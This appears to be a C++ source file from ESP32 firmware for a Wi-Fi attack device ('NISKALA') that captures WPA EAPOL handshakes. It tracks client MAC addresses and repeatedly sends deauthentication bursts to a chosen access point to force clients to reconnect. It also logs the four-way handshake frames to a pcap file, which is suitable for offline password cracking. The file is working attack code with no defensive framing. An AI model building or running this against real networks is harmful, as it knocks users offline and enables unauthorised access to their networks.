#include "eapol.h"
#include "ui_helpers.h"
#include "wifi_state.h"
#include "attack_engine.h"
#include "attack_control.h"
#include "state_machine.h"
#include "recon.h"
#include "pcap_writer.h"
#include <string.h>
#include "freertos/FreeRTOS.h"
#include "freertos/portmacro.h"

bool isEapolRunning = false;
unsigned long eapolStartTime = 0;
int eapolM1 = 0;
int eapolM2 = 0;
int eapolM3 = 0;
int eapolM4 = 0;
int eapolFull = 0;
int eapolPacketCount = 0;
volatile uint32_t eapolRxTotal = 0;
volatile uint32_t eapolRxMgmt = 0;
volatile uint32_t eapolRxData = 0;

static PcapWriter g_eapolPcap;

static bool sawM1 = false;
static bool sawM2 = false;
static bool sawM3 = false;
static bool sawM4 = false;

static portMUX_TYPE g_eapolMux = portMUX_INITIALIZER_UNLOCKED;

struct EapolSnapshot {
  int m1, m2, m3, m4, full, packets;
};
static EapolSnapshot eapolSnap() {
  EapolSnapshot s;
  portENTER_CRITICAL(&g_eapolMux);
  s.m1 = eapolM1; s.m2 = eapolM2; s.m3 = eapolM3; s.m4 = eapolM4;
  s.full = eapolFull; s.packets = eapolPacketCount;
  portEXIT_CRITICAL(&g_eapolMux);
  return s;
}

static void eapolCaptureCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!isEapolRunning) return;
  eapolRxTotal++;
  if (type == WIFI_PKT_MGMT) eapolRxMgmt++;
  else if (type == WIFI_PKT_DATA) eapolRxData++;

  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  uint8_t* p = pkt->payload;
  uint16_t sig_len = pkt->rx_ctrl.sig_len;

  if (type == WIFI_PKT_MGMT) {
    if (sig_len >= 24 && ((p[0] >> 4) & 0x0F) == 0x08 && memcmp(&p[10], g_targetBSSID, 6) == 0) {
      g_eapolPcap.writeFrame(p, sig_len, pkt->rx_ctrl.rssi, pkt->rx_ctrl.channel);
    }
    return;
  }
  if (type != WIFI_PKT_DATA) return;
  if (sig_len < 32) return;

  // Track client (addr2) agar sendDeauthBurst mengirim deauth presisi.
  uint8_t* a2 = &p[10];
  if (memcmp(a2, g_targetBSSID, 6) != 0 && (a2[0] & 0x01) == 0 && a2[0] != 0xFF) {
    uint8_t vm[6]; bool vf = isVictimFound();
    if (vf) getVictimMac(vm);
    if (!vf || memcmp(vm, a2, 6) != 0) { setVictimMac(a2); setVictimFound(true); }
  }

  // Cari header QoS/non-QoS + LLC/SNAP presisi untuk EtherType 0x888E.
  int eapolPos = -1;
  for (int hl = 24; hl <= 26 && hl + 8 <= sig_len; hl += 2) {
    if (p[hl] == 0xAA && p[hl + 1] == 0xAA && p[hl + 2] == 0x03 &&
        p[hl + 3] == 0x00 && p[hl + 4] == 0x00 && p[hl + 5] == 0x00 &&
        p[hl + 6] == 0x88 && p[hl + 7] == 0x8E) {
      eapolPos = hl + 8;
      break;
    }
  }
  if (eapolPos < 0) return;

  // EAPOL header: version(1), type(1), length(2)
  if (eapolPos + 4 > sig_len) return;
  uint8_t eapolType = p[eapolPos + 1];
  if (eapolType != 3) return; // hanya EAPOL-Key yang relevan untuk handshake

  g_eapolPcap.writeFrame(p, sig_len, pkt->rx_ctrl.rssi, pkt->rx_ctrl.channel);

  // Tentukan arah: AP->client jika addr2 == BSSID, client->AP jika addr1 == BSSID
  bool fromAP = (memcmp(&p[10], g_targetBSSID, 6) == 0);
  bool toAP   = (memcmp(&p[4],  g_targetBSSID, 6) == 0);

  portENTER_CRITICAL(&g_eapolMux);
  eapolPacketCount++;

  if (fromAP && !sawM1) { sawM1 = true; eapolM1++; }
  else if (toAP && sawM1 && !sawM2) { sawM2 = true; eapolM2++; }
  else if (fromAP && sawM1 && sawM2 && !sawM3) { sawM3 = true; eapolM3++; }
  else if (toAP && sawM1 && sawM2 && sawM3 && !sawM4) {
    sawM4 = true; eapolM4++; eapolFull++;
  }
  portEXIT_CRITICAL(&g_eapolMux);
}

void startEapolCapture() {
  if (targetSSID.length() == 0) {
    tft.fillScreen(TFT_BLACK);
    drawHeader("EAPOL CAPTURE", TFT_ORANGE);
    tft.setTextFont(2);
    tft.setTextColor(TFT_RED, TFT_BLACK);
    tft.setCursor(10, 40); tft.println("Target not selected.");
    tft.setCursor(10, 60); tft.println("Select an AP first");
    tft.setCursor(10, 80); tft.println("menu EAPOL CAPTURE.");
    delay(300);
    currentState = MAIN_MENU;
    drawMainMenu();
    return;
  }

  radioSetMode(RADIO_AP_STA);
  WiFi.softAP("NISKALA_CAP", "12345678", g_targetChannel, 1);
  delay(400);
  esp_wifi_set_promiscuous_rx_cb(eapolCaptureCb);

  eapolM1 = eapolM2 = eapolM3 = eapolM4 = eapolFull = 0;
  eapolPacketCount = 0;
  sawM1 = sawM2 = sawM3 = sawM4 = false;
  eapolStartTime = millis();
  isEapolRunning = true;
  applyPromiscuousFilter(false);
  esp_wifi_set_channel(g_targetChannel, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous(true);

  g_eapolPcap.setMaxBytes(250000);
  g_eapolPcap.begin("/eapol_capture.pcap");

  drawEapolCapture(0);
  Serial.printf("[EAPOL] Capture start %s ch=%d\n", targetSSID.c_str(), g_targetChannel);
}

void stopEapolCapture() {
  isEapolRunning = false;
  g_eapolPcap.close();
  resetWifiStateAfterAttack();
  Serial.printf("[EAPOL] Capture stop, pcap=%u bytes\n", (unsigned)g_eapolPcap.bytesWritten());
}

void eapolCaptureTick() {
  if (!isEapolRunning) return;

  static unsigned long lastDeauth = 0;
  static unsigned long lastDraw = 0;
  unsigned long now = millis();

  if (now - lastDeauth > 900) {
    lastDeauth = now;
    sendDeauthBurst(g_targetBSSID);
  }
  if (now - lastDraw > 500) {
    lastDraw = now;
    drawEapolCapture(0);
    g_eapolPcap.flush();
  }

  static unsigned long lastSerial = 0;
  if (now - lastSerial > 2000) {
    lastSerial = now;
    Serial.printf("[EAPOL] M1=%d M2=%d M3=%d M4=%d FULL=%d EAPOL=%d RX=%u MGMT=%u DATA=%u\n",
                  eapolM1, eapolM2, eapolM3, eapolM4, eapolFull, eapolPacketCount,
                  eapolRxTotal, eapolRxMgmt, eapolRxData);
  }
}

#if NISKALA_HAS_TFT
void drawEapolCapture(int frame) {
  (void)frame;
  tft.fillScreen(TFT_BLACK);
  drawHeader("EAPOL CAPTURE", TFT_ORANGE);
  tft.setTextFont(1);
  tft.setTextColor(TFT_CYAN, TFT_BLACK);
  tft.setCursor(4, 28);
  tft.print(targetSSID.substring(0, 18));
  tft.print(" ch="); tft.print(g_targetChannel);

  char mac[18];
  snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
           g_targetBSSID[0], g_targetBSSID[1], g_targetBSSID[2],
           g_targetBSSID[3], g_targetBSSID[4], g_targetBSSID[5]);
  tft.setTextColor(TFT_WHITE, TFT_BLACK);
  tft.setCursor(4, 44);
  tft.print(mac);

  EapolSnapshot es = eapolSnap();
  tft.setTextColor(TFT_GREEN, TFT_BLACK);
  tft.setCursor(4, 66);
  tft.printf("M1:%d  M2:%d  M3:%d  M4:%d", es.m1, es.m2, es.m3, es.m4);
  tft.setCursor(4, 82);
  tft.printf("FULL:%d  EAPOL:%d", es.full, es.packets);

  unsigned long elapsed = (millis() - eapolStartTime) / 1000;
  tft.setTextColor(TFT_YELLOW, TFT_BLACK);
  tft.setCursor(4, 102);
  tft.print("TIME:"); tft.print(elapsed); tft.print("s");

  drawFooter("TOMBOL = STOP");
}
#else
void drawEapolCapture(int) {}

#endif

String buildEapolJson() {
  String j = "{\"target\":\"" + String(targetSSID) + "\",";
  j += "\"bssid\":\"";
  char mac[18];
  snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
           g_targetBSSID[0], g_targetBSSID[1], g_targetBSSID[2],
           g_targetBSSID[3], g_targetBSSID[4], g_targetBSSID[5]);
  j += String(mac);
  j += "\",\"channel\":" + String(g_targetChannel);
  EapolSnapshot es = eapolSnap();
  j += ",\"m1\":" + String(es.m1);
  j += ",\"m2\":" + String(es.m2);
  j += ",\"m3\":" + String(es.m3);
  j += ",\"m4\":" + String(es.m4);
  j += ",\"full\":" + String(es.full);
  j += ",\"packets\":" + String(es.packets);
  j += ",\"uptime_s\":" + String((unsigned long)(millis()/1000));
  j += "}";
  return j;
}